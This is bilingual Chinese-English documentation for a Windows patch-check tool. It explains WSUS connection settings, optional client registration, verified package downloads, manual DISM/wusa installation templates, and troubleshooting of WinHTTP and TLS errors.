New WSUS entries default to **HTTP 8530**, which sends traffic in cleartext. Prefer **HTTPS 8531** when the server supports TLS.

| 字段 / Field | 图形版设置 | Desktop settings |
| --- | --- | --- |
| 协议 / Protocol | 选择 HTTP 或 HTTPS。切换时保留主机，自动填入对应默认端口。 | Choose HTTP or HTTPS. Switching keeps the host and fills the corresponding default port. |
| 地址 / Host | 选择 IDC 自动填入 IP，或手动填写内网 IPv4 或完整域名，如 `wsus.corp.example`。HTTPS 优先填写证书 SAN 覆盖的域名。若用 IP，证书须包含相应 IP SAN。 | Select an IDC to fill in its IP or enter a private IPv4 address or FQDN, such as `wsus.corp.example`. For HTTPS prefer a name covered by the certificate SAN. An IP requires a matching IP SAN. |
| 端口 / Port | HTTP 自动填 `8530`，HTTPS 自动填 `8531`。自定义端口请在选择协议后手动修改。 | HTTP fills `8530`. HTTPS fills `8531`. Enter a custom port after choosing the protocol. |

再次打开时恢复本次运行已应用的设置，包括上次的登记选择。编辑地址会清除旧测试结果和两项传输例外。修改已应用地址的协议、主机或端口还会取消登记授权。程序不会自动尝试其他端口或协议。

Reopening restores this session’s applied settings, including the registration choice. Edits clear the test result and both transport exceptions. Changing the protocol, host or port of an applied address also revokes registration permission. The app never tests another port or switches protocol automatically.

在地址窗口点击 **测试连接**，程序先对所填私网 IPv4 或该域名固定的一个私网 IPv4 和指定端口测试 TCP 连接，超时 8 秒。连通后仅向同一地址调用 `GetConfig`，不发送本机名称或客户端 ID，不登记本机、不下载文件。TCP 可达只能确认端口接受连接。`GetConfig` 成功表示可读取配置。如果服务器明确要求登记，测试结果会提示。可通过实时查询核对授权和文件位置。实际可读性仍需下载时验证。点击 **应用** 仅在本次运行中使用当前设置。

**Test connection** first checks TCP on the specified private IPv4 or one pinned private IPv4 for the hostname, using the chosen port and an eight-second timeout. On success it calls only `GetConfig` on the same endpoint, without sending the client hostname or ID, registering the host or downloading files. TCP reachability means the port accepted a connection. A successful `GetConfig` confirms configuration access and displays any explicit registration requirement. Use a live query to check authorization and file locations. Only a download tests actual file access. **Apply** uses the settings for this session.

| 地址 / Origin | 可用文件来源 | Permitted file sources |
| --- | --- | --- |
| `https://` | 默认仅同主机、同端口的 HTTPS 文件。 | HTTPS on the same host and port by default. |
| `https://` + **允许同机 HTTP 8530 下载 / Allow HTTP content on port 8530** | 额外允许同主机的 HTTP 8530 文件。元数据仍走 HTTPS。 | Also allows HTTP files on the same host at port 8530. Metadata still uses HTTPS. |
| `http://` | 仅同主机、同端口的 HTTP 文件。两项 HTTPS 选项均不可用。 | HTTP on the same host and port only. Both HTTPS options are unavailable. |

**优先使用 HTTPS。** HTTP 流量可被旁观者读取或篡改。若元数据走 HTTP，实时查询和下载时会暴露主机名和客户端 ID。两项 HTTPS 选项默认关闭，应用后只对本次运行的当前地址有效，编辑地址会清除两项。

**Prefer HTTPS.** HTTP traffic can be read or modified in transit. Using HTTP for metadata also exposes the hostname and client ID during live queries and downloads. Both HTTPS options are off by default. Once applied, they last for this address and session only. Editing the address resets both.

**使用 HTTPS 时默认验证证书。** 请优先修复名称、信任链或时间问题。手动勾选 **跳过证书校验** 后，测试、实时查询和下载均无法可靠确认 WSUS 身份。冒充服务器的第三方可能在查询或下载时获取主机名、客户端 ID 及登记信息。系统仍可能拒绝已吊销的证书。

**HTTPS validates the certificate by default.** Correct the name, trust chain or clock first. With **Skip certificate checks** selected, the client cannot reliably identify WSUS during testing, queries or downloads. An impersonator could obtain the hostname, client ID and any registration details during a query or download. Windows may still reject revoked certificates.

##### WSUS 按需登记 / WSUS registration on request

**图形版新地址默认勾选“允许 WSUS 按需登记本机”。** 清空后重新打开也使用此默认值。首次填写协议、主机和端口会保留当前选择，包括手动取消勾选。如不允许登记，请在 **应用** 前取消勾选。仅在勾选并应用后，**实时查询 WSUS** 或下载才会按服务器要求登记。**测试连接** 不登记。

**The GUI preselects Allow WSUS registration if required for new addresses**, including after clearing and reopening the dialog. Initial protocol, host and port entry preserves your choice, including an unchecked box. Clear it before **Apply** to prevent registration. Only **Query WSUS** or a download can register the host, and only when the applied option is checked and the server requires it. **Test connection** never registers the host.

打开 **下载配置 → WSUS** 时，图形版自动离线读取本机登记信息，不连接 WSUS、不登记。勾选登记后，可用 **查看 / 补录** 核对九项信息。自动读取的值只读且优先使用。只补录运行程序这台机器的实际缺项，切勿填写选包目标系统的信息。点 **保存** 后回到地址窗口点 **应用**。如出现 `REGISTRATION_INFO`，请按失败字段回此处补录。[查看九项字段说明](design/nemes-local/README.md#本机登记信息--local-registration-details)

Opening **WSUS** automatically reads local registration details offline without contacting WSUS or registering. With registration selected, choose **View / Fill in** to review nine fields. Automatic values are read-only and take precedence. Fill only missing values verified on the computer running the app. Never use the package target's details. Select **Save**, then **Apply** in the address dialog. For `REGISTRATION_INFO` return here to supply the missing field. [See the field guide](design/nemes-local/README.md#本机登记信息--local-registration-details).

补录值仅在本次运行中用于同一 WSUS 的按需登记。改换已应用的地址、清空设置、取消登记并应用或退出程序后不再沿用。补录值不写入配置文件或报告，不用于连接测试，也不影响本机扫描结果或补丁适用性。

Manual values stay in memory for registration with the same WSUS in this session. Changing the applied address, clearing the settings, applying with registration unchecked or exiting the app discards them. They never enter configuration files, reports, connection tests, scan decisions or patch applicability checks.

PowerShell 和完整版 Rust 命令行不支持补录，仍默认关闭登记。需指定 WSUS 地址并分别添加 `-AllowWsusRegistration` 或 `--allow-wsus-registration`。允许登记时，PowerShell 的 `-WsusQueryOnly` 也可能触发登记。

PowerShell and the full Rust CLI do not accept manual values. Registration remains off by default in both. Specify a WSUS URL and add `-AllowWsusRegistration` or `--allow-wsus-registration` respectively. When permitted, even a PowerShell `-WsusQueryOnly` request may trigger registration.

服务器可通过 `GetConfig.IsRegistrationRequired=true` 或结构化的 `SOAP_RegistrationRequired` 故障要求调用 `RegisterComputer`。登记时向该服务器发送本机 DNS 名称、操作系统及版本、架构、硬件厂商与型号、BIOS 信息及 Windows 更新客户端版本等。即使为其他系统备包，登记的也是运行程序的本机。WSUS 可能保留这些信息。HTTP 明文可能被截取或篡改，建议使用通过证书验证的 HTTPS。

The client calls `RegisterComputer` only with permission and either `GetConfig.IsRegistrationRequired=true` or a structured `SOAP_RegistrationRequired` fault. It sends the actual local DNS name, OS and version, architecture, hardware manufacturer and model, BIOS details and Windows Update client version to that server, even when preparing packages for another system. WSUS may retain the information. Use certificate-validated HTTPS to protect against interception or tampering over cleartext HTTP.

**控制台出现 `Windows 0.0` 或“尚未上报状态”时**，请留意身份验证本身就可能留下不完整的计算机记录。允许登记后，身份验证可能使用本机完整 DNS 名称。登记只提供主机信息。工具不会上报更新安装状态或自查结果，不更改系统更新源。登记后仍可能显示“尚未上报状态”，也无法保证 WSUS 提供完整 MSU。

**If the console shows `Windows 0.0` or “Not yet reported,”** authentication during a query or download may already have created a partial computer record. With registration allowed, authentication may use the local fully qualified DNS name. Registration supplies host information. The tool never reports update installation status or scan results and leaves the Windows Update source unchanged. The console may still show no status after registration. MSU availability remains dependent on WSUS.

下载后导出 `result.json`，在 `Downloads` 中查看 `AllowWsusRegistration`（是否授权）、`RegistrationAttempted`（是否尝试登记）和 `Registered`（WSUS 是否确认接受）。即使登记成功，后续查询仍可能失败。

After a download, export `result.json` and check `Downloads`. `AllowWsusRegistration` records permission, `RegistrationAttempted` indicates whether registration was attempted and `Registered` indicates whether WSUS confirmed it. A later query can still fail.

若 WMI 缺少系统信息，Rust 和 PowerShell 均可通过 `RtlGetVersion` 和 `GetProductInfo` 核实 Windows 版本及产品信息。自动获取 BIOS 发布日期时读取 WMI 或本机注册表。自动获取更新代理版本时只读 `System32\wuaueng.dll` 的文件版本。必要字段仍无法核实时，不填入猜测值、不发送登记请求。

If WMI lacks OS details, both Rust and PowerShell can use `RtlGetVersion` and `GetProductInfo` to verify the Windows version and product. Automatic collection reads the BIOS release date from WMI or the local registry. It obtains the update agent version only from the file version of `System32\wuaueng.dll`. If required fields remain unverified, the client never invents values or sends a registration request.

##### 选包和下载 / Select and download packages

打开选包窗口时，程序按本机 Windows 产品类型（服务器或客户端）和内部版本号推荐目标系统，无需先扫描。可以切换到其他系统。没有匹配项时请手动选择。程序不会自动勾选 KB。

The picker suggests a target system using the local Windows product type (server or client) and build, even before a scan. You can switch systems. Choose one manually if there is no match. No KBs are selected automatically.

**内置离线基线** 列出首选文件格式及参考大小。要了解内网实际提供的文件，请在选包窗口单击 **实时查询 WSUS**。查询结果单独显示，可滚动查看。切换系统时会清空结果。

The **Built-in offline baseline** lists the preferred package format and reference size. Select **Query WSUS** in the picker to see what the intranet server offers. Results appear in a separate scrollable area and clear when you switch systems.

| 操作 / Action | 如何选包 | Packages |
| --- | --- | --- |
| **实时查询 WSUS / Query WSUS** | 查询所选系统的所有基线 KB，无需先勾选。查询元数据和文件位置，不下载补丁。 | Look up all baseline KBs for the target system without selecting any checkboxes. Look up metadata and file locations without downloading packages. |
| **下载所选 / Download selected** | 选择目标系统及内部版本号，勾选需要的 KB。前置包需单独勾选。即使本机已安装或不适用，也可为其他主机备包。 | Choose the target OS and build, then select the exact KBs, including any prerequisites. You can prepare packages for another host regardless of local installation or applicability. |
| **下载缺项 / Download missing** | 本机扫描有可下载的缺项时可用。重新核对安装记录，跳过已覆盖的更新，按需获取缺失补丁和必要前置包。 | Available when a scan identifies eligible missing updates. The app rechecks local records, skips covered updates and retrieves missing packages and required prerequisites. |

**WSUS 包选择。** KB5138063 直接查询与内置摘要匹配的 EXE。其余更新优先下载已核验的完整 x64 CAB。WSUS 只提供匹配的完整 MSU 时，直接下载 MSU。如果首次请求完整 CAB 时返回 HTTP 404/410，程序会尝试同一更新的可用 MSU。续传失败、来源被拒或校验失败均不改取 MSU。下载成功不代表文件适用于本机，也不会触发安装。

**WSUS package selection.** For KB5138063, both editions request the EXE matching the pinned digest. For other updates they prefer a verified full x64 CAB. If WSUS offers only a matching full MSU, the client downloads that MSU directly. If the initial request for a full CAB returns HTTP 404/410, the client tries an available MSU for the same update. Failed range requests, source rejections and failed verification never trigger a switch to MSU. A successful download neither establishes local applicability nor starts installation.

扫描、输入或应用地址、切换系统和选择 KB 均离线。图形版仅在测试连接、实时查询或确认下载时联系 WSUS。两种下载方式都会重新查询。选包、查询和下载均不改变本机补丁清单或安全结论，也不会自动生成报告。

Scanning, editing or applying an address, switching systems and selecting KBs stay offline. Only a connection test, live query or confirmed download contacts WSUS. Both download actions query again. Selections, queries and downloads leave the host plan and verdict unchanged and never trigger report export.

**PowerShell 和完整版命令行** 仍使用完整 URL，建议显式指定内网 HTTPS 地址和端口，如 `https://wsus.corp.example:8531`。仅填主机名或 IP 会被拒绝。HTTPS 省略端口时使用 443，HTTP 省略端口时使用 8530。指定地址后默认自动下载本机缺项。PowerShell 同时指定 `-WsusQueryOnly` 和 `-WsusUrl` 时仅查询本机缺项及需要的前置包，不下载补丁。无缺项时不查 WSUS。省略 WSUS 参数即离线检查。运行前请替换示例地址。

**PowerShell and the full CLI** take a complete URL. Specify the internal HTTPS address and port explicitly, for example `https://wsus.corp.example:8531`. A bare hostname or IP is rejected. Omitting the port uses 443 for HTTPS or 8530 for HTTP. Providing the address downloads eligible missing packages by default. In PowerShell, combine `-WsusQueryOnly` with `-WsusUrl` to look up local missing updates and required prerequisites without downloading them. With no missing updates, the script skips the lookup. Replace the example below or omit the entire option for an offline check.

```powershell
# 仅查询 / Query only
.\scripts\check-nemesiis.ps1 -WsusUrl https://wsus.corp.example:8531 -WsusQueryOnly

# 仅在已允许登记时使用 / Use only when client registration is authorized
.\scripts\check-nemesiis.ps1 -WsusUrl https://wsus.corp.example:8531 -WsusQueryOnly -AllowWsusRegistration

# 下载本机缺项 / Download missing packages
.\scripts\check-nemesiis.ps1 -WsusUrl https://wsus.corp.example:8531

# Windows 完整版 / Full Windows edition
.\x2shell-check.exe nemes-local --wsus-url https://wsus.corp.example:8531
```

| 选项 / Option | PowerShell | Windows Rust CLI |
| --- | --- | --- |
| 显式 HTTP 源 / Explicit HTTP origin | `-WsusUrl http://wsus.corp.example:8530` | `--wsus-url http://wsus.corp.example:8530` |
| 允许 WSUS 按需登记本机 / Allow WSUS registration if required | `-AllowWsusRegistration` | `--allow-wsus-registration` |
| 允许同机 HTTP 8530 文件 / Allow HTTP content on port 8530 | `-AllowWsusHttpContent` | `--allow-wsus-http-content` |
| 跳过证书校验 / Skip certificate checks | `-SkipWsusCertificateCheck` | `--skip-wsus-certificate-check` |

登记选项需指定 WSUS 地址。后两项仅可与显式指定的 HTTPS 地址搭配。风险与图形版相同。

Registration requires an explicit WSUS URL. The last two options require an explicit HTTPS URL. The same risks apply as in the GUI.

**查询范围。** 两版通过 [MS-WUSP](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wusp/b8a2ad1d-11c4-4b64-a2cc-12771fcb079b) 按已知 WSUS 子包及匹配父包的 UpdateID 和修订号调用 `GetExtendedUpdateInfo2`，再用 `GetFileLocations` 按内置摘要补查文件地址。只有仍未找到已知文件地址的目标才需要限量执行 `SyncUpdates` 和 `GetExtendedUpdateInfo`。实时发现的直接替代项仅供复核，不计入修复结论，也不会自动替换下载目标。客户端分组、审批和查询上限会影响结果。服务器可能记录主机名和客户端 ID。

**Query scope.** Both editions use [MS-WUSP](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wusp/b8a2ad1d-11c4-4b64-a2cc-12771fcb079b) to look up known WSUS child and matching parent identities and revisions via `GetExtendedUpdateInfo2`, then request remaining locations by pinned digest via `GetFileLocations`. Only targets still lacking a known file location need bounded `SyncUpdates` and `GetExtendedUpdateInfo` queries. Direct successors discovered at runtime are advisory. They never change the local verdict or replace a download target. Client groups, approvals and query limits affect visibility. WSUS may log the hostname and client ID.

**文件校验。** 仅使用 WSUS 实际返回且符合上表的同主机文件地址。CAB 和 EXE 必须匹配内置清单。未收录的 CAB、EXE、差分文件和跨主机来源请走企业更新流程。若所需完整 MSU 的修订与内置记录不同，仅在通过证书验证的 HTTPS 连接取得元数据、UpdateID 和 KB 一致且文件信息通过校验时才接受。所有文件均须通过大小、SHA-256 和微软签名校验。

**File verification.** The tool uses only same-host file URLs returned by WSUS that meet the rules above. CAB and EXE files must match the built-in catalog. Use your enterprise update process for unlisted files, deltas and external hosts. A different revision of a full MSU requires metadata over validated HTTPS, the same UpdateID and KB, and verified file details. All files must pass size, SHA-256 and Microsoft signature checks.

通过校验的文件保存在 EXE 或脚本旁的 `Packages`。点击 **下载补丁** 旁的 **打开补丁目录** 会按需在安全路径下创建并打开目录，不生成报告。WSUS 仅支持 RFC 1918 私网 IPv4，无需另发清单。两种来源均不调用 Windows 更新代理（WUA），不改更新源或策略，不自动重启。`Downloads.State` 独立于安全结论和退出码。详见[操作指南](release/nemes-local/START-HERE.txt)。

Verified files go into `Packages` beside the EXE or script. **Open packages** beside **Download patches** creates the folder on demand after checking the path and opens it without exporting a report. WSUS requires RFC 1918 private IPv4 addresses and needs no separate manifest. The tool never invokes Windows Update Agent (WUA), changes the update source or policy, or reboots the host. `Downloads.State` is separate from the verdict and exit code. See the [operator guide](release/nemes-local/START-HERE.txt).

##### 补丁安装 / Install packages

**图形版、Rust 命令行和 PowerShell 脚本都不会调用安装程序或重启主机。** 在 GPUI 或无 GPU 的 Win32 主窗口点击 **手动安装** 即可查看双语步骤和命令模板。未下载或下载失败时也能打开。先向安全团队索取适用的完整包，或在获准联网的设备上从 [Microsoft Update Catalog](https://www.catalog.update.microsoft.com/) 获取匹配的完整安装包。不要使用未完成下载的临时文件或校验失败的文件。

**The GUI, Rust CLI and PowerShell script never launch an installer or reboot the host.** Choose **Manual install** in the GPUI or Win32 main window for bilingual steps and command templates, even before a download or after a failure. Obtain a suitable full package from your security team or get the matching installer from [Microsoft Update Catalog](https://www.catalog.update.microsoft.com/) on an approved internet-connected device. Avoid partial downloads and files that failed verification.

**复制命令** 为每个 `VERIFIED` 或 `CACHED` 文件只写一次完整路径。每行以 `#` 开头。新开管理员 PowerShell，按包逐行核对并去掉 `#`。先给该包的变量赋值，再在同一会话中预检，确认适用后再决定是否安装。`result.json` 里 `Downloads.Items[]` 的 `PrecheckCommand` 和 `InstallCommand` 仍各自包含完整路径。**复制 MSU 地址** 仅复制去重后的微软更新目录链接，每行一个，不发起公网访问。剪贴板可能包含本机路径。

**Copy commands** includes the full path once per `VERIFIED` or `CACHED` file. Each line starts with `#`. In a new elevated PowerShell session, review and uncomment one line at a time. Assign the path variable for that package first, run its precheck in the same session and confirm applicability before installing. In `result.json`, `PrecheckCommand` and `InstallCommand` under `Downloads.Items[]` still include the full path in each command. **Copy MSU link** copies unique Microsoft Update Catalog links, one per line, without accessing the internet. The clipboard may contain local paths.

**在目标机上操作。** 有缺项但未下载或下载失败时，两版报告的“补丁包结果”也提供步骤。先核对 Windows 版本、架构、.NET 分支和适用 KB，验证 SHA-256 和微软签名，按要求安装缺失的前置包。在管理员 PowerShell 中将模板里的 `<CAB>`、`<MSU>` 或 `<EXE>` 换成已核验文件的完整路径（含扩展名），保留引号。每次仅去掉一条命令前的 `#`。仅当 CAB 预检成功、`Applicable` 为 `Yes`、尚未安装且无挂起状态时，才对同一文件执行 `/Add-Package`。也可双击已核验的完整 MSU。对同一更新只选一种方式。

**On the target host.** For missing updates, both reports include steps under Package results even without a successful download. Check Windows version, architecture, .NET branch and applicable KBs. Verify SHA-256 and the Microsoft signature, then install required prerequisites first. In elevated PowerShell, replace `<CAB>`, `<MSU>` or `<EXE>` with the verified full path including its extension. Keep the quotes. Uncomment one command at a time. Use `/Add-Package` on the same CAB only if preflight succeeds, `Applicable` is `Yes`, the package is absent and nothing is pending. You can also double-click a verified full MSU. Use one method per update.

```powershell
# CAB 适用性检查 / Check CAB applicability
# & "$env:SystemRoot\System32\dism.exe" /Online /English /Get-PackageInfo '/PackagePath:<CAB>'

# 仅当适用且已获准变更时执行 / Run only if applicable and authorized
# & "$env:SystemRoot\System32\dism.exe" /Online /Add-Package '/PackagePath:<CAB>' /Quiet /NoRestart

# MSU 核对摘要 / Compare the MSU digest
# Get-FileHash -LiteralPath '<MSU>' -Algorithm SHA256

# MSU 手动安装 / Manual MSU installation
# & "$env:SystemRoot\System32\wusa.exe" '<MSU>' /quiet /norestart

# KB5138063 核对摘要和微软签名后手动打开安装向导 / Verify the hash and Microsoft signature before opening the installer
# Get-FileHash -LiteralPath '<EXE>' -Algorithm SHA256
# Get-AuthenticodeSignature -LiteralPath '<EXE>'
# & '<EXE>'
```

安装可能中断服务，请在批准的维护窗口内进行。遇到缺少前置包、安装失败或需要重启时暂停。按要求安排整机重启，再重新扫描核实补丁是否生效。

Installation may interrupt services. Use an approved maintenance window. Stop if a prerequisite is missing, the installation fails or a reboot is required. Schedule the required reboot and rescan to verify remediation.

##### WSUS 查询排障 / WSUS troubleshooting

**下载失败或部分失败时，图形版会自动滚动到具体错误。** 先看失败的 KB 和状态，再核对前置包。若已扫描并导出，请在 `result.json` 的 `Downloads.Items[]` 逐项查看 `KB`、`ForKB` 和 `State`。`INCOMPLETE` 表示至少一项未就绪。`BLOCKED` 请先查对应前置包失败的原因。

**When all or part of a download fails, the desktop app scrolls to the error.** Check the affected KB and status, then any prerequisites. After a scan and export, review `KB`, `ForKB` and `State` in `Downloads.Items[]` in `result.json`. `INCOMPLETE` means at least one item is unavailable. For `BLOCKED` check the prerequisite failure first.

**2.8.8 独立版 OSS 域名实测 / Standalone OSS hostname test**

在 Server 2019 x64 的全新可写目录中，将 `oss-packages.csv` 放在 `IIS-check.exe` 旁。为 KB5143582 的 x64 行填写使用域名的主 URL。打开该目录中的 PowerShell，运行以下命令。它会实际下载完整包到 `Packages` 并核验，可能产生较大流量。无需先扫描，不安装、不重启、不生成扫描报告。

On Server 2019 x64, use a fresh writable folder. Place `oss-packages.csv` beside `IIS-check.exe` and set a hostname-based primary URL for KB5143582 x64. Run the following in PowerShell from that folder. It downloads and verifies the full package in `Packages`, which may use substantial bandwidth. It requires no scan and performs no installation, reboot or scan report export.

```powershell
.\IIS-check.exe --test-oss KB5143582 | ConvertFrom-Json
```

仅 `Result=PRIMARY_VERIFIED`（退出码 0）证明主地址完成整包传输并通过校验。缓存命中、仅备用地址成功或部分传输均不算通过。`Recovered12009` 统计兼容路径触发次数，数值为零也可能成功。现场网络仍需实测，下载结果不能判定补丁适用性。

Only `Result=PRIMARY_VERIFIED` (exit 0) confirms a complete verified transfer from the primary URL. A cache hit, backup-only success or partial transfer does not qualify. `Recovered12009` counts uses of the compatibility path and may be zero on success. The local network still needs testing. This result cannot establish patch applicability.

**域名下载在 0 B 报 `WinHttpSetOption(RESOLUTION_HOSTNAME) 12009`。** [微软文档](https://learn.microsoft.com/windows/win32/winhttp/option-flags#winhttp_option_resolution_hostname)列出该选项从 Windows 10 21H1 开始支持。v2.8.7 起，独立版在发送前遇到此错误会自动直连已核验的 IPv4，保留原域名、端口、HTTPS 校验和签名查询参数。OSS 和 WSUS 均适用。无需改 CSV、关闭证书校验或切换更新源。PowerShell 已使用固定 IP 直连。

**WinHTTP error 12009 at 0 B.** For OSS and WSUS hostnames, version 2.8.7 handles the unsupported `RESOLUTION_HOSTNAME` option before sending the request. The native client connects to the validated IPv4 address and preserves the HTTP host, TLS server name, certificate policy and signed URL. PowerShell already connects to the pinned address.

**读到一半报 `WinHttpReadData 12030`。** 例如，KB5137299 的 CAB 已收到 `31911097 / 106487352 B`，说明客户端已开始读取文件。按[微软对错误 12030 的说明](https://learn.microsoft.com/en-us/windows/win32/winhttp/error-messages#ERROR_WINHTTP_CONNECTION_ERROR)，连接可能被重置或终止，也可能存在 SSL 协议兼容问题。仅凭错误码无法定位断开位置。请按时间对照 IIS 内容请求、代理与防火墙日志，检查每次是否在相近字节数或耗时处中断，以及是否允许 `Range` 和 `206` 响应。

**`WinHttpReadData 12030` partway through a download.** In the KB5137299 example, `31911097 / 106487352 B` shows the client had started reading the CAB. [Microsoft lists connection reset, termination or SSL protocol incompatibility for 12030](https://learn.microsoft.com/en-us/windows/win32/winhttp/error-messages#ERROR_WINHTTP_CONNECTION_ERROR). The code alone cannot identify which device interrupted the transfer. Compare IIS content requests, proxy and firewall logs for the same period. Check for recurring byte counts or elapsed times and whether `Range` requests and `206` responses pass through.

查看 `Downloads.Items[].TransferDiagnostic` 的 `Stage`、`Code` 和可用的 `NativeCode`。比较 `ReceivedBytes` 与 `ExpectedBytes`。`GetAttempts` 统计文件 GET 总次数，`RangeRequests` 统计其中的范围请求次数。正常续传也会增加计数。

Review `Stage`, `Code` and any `NativeCode` under `Downloads.Items[].TransferDiagnostic`. Compare `ReceivedBytes` with `ExpectedBytes`. `GetAttempts` counts file GETs and `RangeRequests` counts the subset that requested a byte range. Normal continuation requests also increase the counts.

| 阶段 / Stage | 检查项 | What to check |
| --- | --- | --- |
| `Request` / `Response` / `Receive` | 核对文件端口、TLS、HTTP 状态、代理及 OSS 或 IIS 日志。字节不足时检查连接中断或超时。 | Check the file port, TLS, HTTP status, proxy and OSS or IIS logs. For a short read, check disconnects and timeouts. |
| `Directory` / `Create` / `Write` / `Publish` | 核对 `Packages` 的安全路径、创建和重命名权限、磁盘空间及文件占用。 | Check the `Packages` path, create and rename permissions, free space and file locks. |
| `Cache` / `Verify` | 核对已有缓存文件的大小、SHA-256、微软签名及本机信任链。请勿安装未通过校验的文件。 | Check cached file size, SHA-256, Microsoft signature and the local trust chain. Do not install files that fail verification. |

**WSUS 与 OSS 大文件下载。** 两版首次下载 128 MiB 及以上的文件时，从第一个字节起就用 HTTP `Range` 分段，每段最多 8 MiB，单个文件总时限 2 小时。小于 128 MiB 的文件先请求完整文件，总时限 20 分钟。网络超时、连接重置或写入部分数据后正文提前结束时，程序可向同一 URL 请求剩余内容。`206` 的范围和总长必须匹配。若服务器忽略 `Range` 并返回完整 `200` 响应，客户端从头接收，已有部分不会重复拼接。

**Large WSUS and OSS downloads.** Both editions start new downloads of 128 MiB or more in HTTP `Range` segments of up to 8 MiB, starting at byte zero, with a two-hour limit per file. Smaller files start with a full GET and have a 20-minute limit. Timeouts, connection resets or an early end after a partial write can trigger recovery at the same URL. Each `206` must match the requested range and total size. If the server ignores `Range` and sends a full `200`, the client receives it from byte zero without appending it to earlier data.

每个 128 MiB 区间最多恢复 4 次，连续无进展只重试一次。正常分段不占恢复次数。GET 等待响应及读取各限 90 秒，WSUS SOAP 响应超时为 60 秒。同一任务的分段请求不换源、不额外登记。

Each 128 MiB block allows four recoveries with only one consecutive retry without progress. Normal segments do not count against this limit. File GETs allow 90 seconds for response waits and reads. WSUS SOAP responses have a 60-second timeout. Range requests in a job keep the same source and do not repeat registration.

**暂停和跨次续传。** 下载时显示已接收字节数、速度和重试次数。图形版可暂停、继续、取消。交互式 PowerShell 控制台按 P 暂停或继续，按 Q 取消。网络调用返回后处理这些操作。取消或网络中断后再次请求相同补丁，程序复核 `Packages` 中的 `.part` 和 `.checksums`，从首个不完整或损坏的 1 MiB 分段开始续传。更换来源、对象路径、证书校验模式或补丁摘要时重新下载。OSS 签名参数可以更新。续传文件不能安装，如需释放空间，退出程序后一并删除。

**Pause and resume across sessions.** The GUI shows bytes, speed and retries and supports pause, resume and cancellation. In an interactive PowerShell console, press P to pause or resume and Q to cancel. An outstanding network call can delay these controls. After cancellation or network interruption, request the same package again. The app rechecks the `.part` and `.checksums` files in `Packages` and resumes at the first incomplete or damaged 1 MiB block. A different source, object path, certificate mode or package digest starts a fresh download. OSS signed queries may be renewed. Never install recovery files. To reclaim space, close the application and remove both files.

两版支持标准 HTTP 分块传输（`chunked`）。若代理同时发送 `Content-Length` 和 `Transfer-Encoding: chunked`，程序会拒绝该响应。解码后的文件大小必须与预期完全一致，哈希和微软签名校验保持不变。无需调整系统更新设置。

Both editions support standard HTTP chunked transfers. Responses carrying both `Content-Length` and `Transfer-Encoding: chunked` are rejected. The decoded size must match exactly. Hash and Microsoft signature checks still apply. No Windows Update changes are required.

若 WSUS 的首次 CAB 请求返回 HTTP 404/410 后改取 MSU，`Downloads.Items[]` 中的 `CabMissing` 会记录原 CAB 缺失。查看 `CabTransferDiagnostic` 和可用的 `CabServerMessage` 了解首次报错，再按 `PackageType` 和 `State` 判断最终下载结果。

If the client tries an MSU after HTTP 404/410 on the initial WSUS CAB request, `CabMissing` in `Downloads.Items[]` records the missing CAB. Check `CabTransferDiagnostic` and any `CabServerMessage` for the initial failure, then `PackageType` and `State` for the final result.

**服务端原文 / Server response** 仅在收到服务器返回的错误且有可显示内容时提供，保留原语言。可能包含 HTTP 状态行、SOAP Fault 的 `faultstring` 和 `detail.Message`、符合条件的简短纯文本或 IIS HTML 页面标题。摘要有长度限制，检测到凭据、Cookie 等敏感内容时会省略相关文字，不回显整段响应。

A brief **Server response** appears in its original language only when the server returns an error with displayable content. It can include the HTTP status line, SOAP Fault `faultstring` and `detail.Message`, eligible short plain text or the title of an IIS HTML page. The excerpt is length-limited. The tool omits detected sensitive content such as credentials or cookies and does not display full responses.

在 `result.json` 中，查询失败看 `Downloads.Diagnostic.ServerMessage`，文件失败看对应 `Downloads.Items[].ServerMessage`。若服务端没有提供文字、编码不支持或内容被过滤，可能只显示 HTTP 状态或没有可用的服务端摘要。超时且无响应时，查询看 `Downloads.Diagnostic`，文件传输看该项 `TransferDiagnostic`。超时本身无法确定服务端原因。

In `result.json`, check `Downloads.Diagnostic.ServerMessage` for a failed query and `Downloads.Items[].ServerMessage` for a failed file. If the server supplies no text, the encoding is unsupported or filtering removes text, you may see only an HTTP status or no excerpt. For timeouts without a response, use `Downloads.Diagnostic` for queries or the item's `TransferDiagnostic` for file transfers. A timeout alone cannot identify a server-side cause.

**仅供内部排障。** 服务端文字不可信，不参与重试、校验或安全判定。请勿照其指示执行操作。摘要仍可能含内网信息。联系管理员时先提供阶段和错误码，确需分享摘录时先人工脱敏。请勿转发完整报告、内网截图或凭据。

**For internal troubleshooting only.** Treat server text as untrusted. It never controls retries, verification or the security verdict. Do not follow instructions in it. Excerpts may still contain internal details. Give administrators the stage and code first. Manually redact any excerpt before sharing it. Keep full reports, internal screenshots and credentials private.

| 信号 / Signal | 检查项 | What to check |
| --- | --- | --- |
| TCP / DNS | `TCP_REFUSED` 或 `TCP_TIMEOUT` 时核对监听、路由和防火墙。WinHTTP 12007 核对内网解析。`DNS_PIN` 说明 WinHTTP 无法固定解析地址。 | For `TCP_REFUSED` or `TCP_TIMEOUT` check the listener, route and firewall. For WinHTTP 12007 check internal DNS. `DNS_PIN` means WinHTTP could not pin the resolved address. |
| HTTPS 8530 · 12175 | 8530 常用明文 HTTP。先核对该端口是否绑定 TLS，再手动选择正确协议。跳过证书校验无法启用 TLS。 | Port 8530 commonly serves plain HTTP. Check whether that port has a TLS binding and select the configured protocol manually. Skipping certificate checks cannot enable TLS. |
| HTTPS 8531 · 12002 | 查看 `TransportPhase` 或 `Operation`。连接或发送阶段核对绑定、TLS、证书域名和防火墙。等待响应阶段核对 `WsusPool`、`ClientWebService` 及 IIS 日志。SOAP 响应超时为 60 秒，超时本身无法确定原因。 | Check `TransportPhase` or `Operation`. For connect or send timeouts check the binding, TLS, certificate name and firewall. For response timeouts check `WsusPool`, `ClientWebService` and IIS logs. The SOAP response timeout is 60 seconds. A timeout alone cannot identify the cause. |
| `TLS_CERT_CN_INVALID` | 证书名称不匹配。若填了 IP，请改填证书 SAN 覆盖的完整域名。 | The certificate name does not match. If you entered an IP, try the FQDN on the certificate SAN. |
| `TLS` / WinHTTP 12175 | 安全连接失败，具体原因还需核实。核对 HTTPS 绑定、证书 SAN、有效期、内网 CA 信任链和两端时钟。 | The secure connection failed. Check HTTPS bindings, certificate SAN and validity dates, the internal CA trust chain and both clocks. |
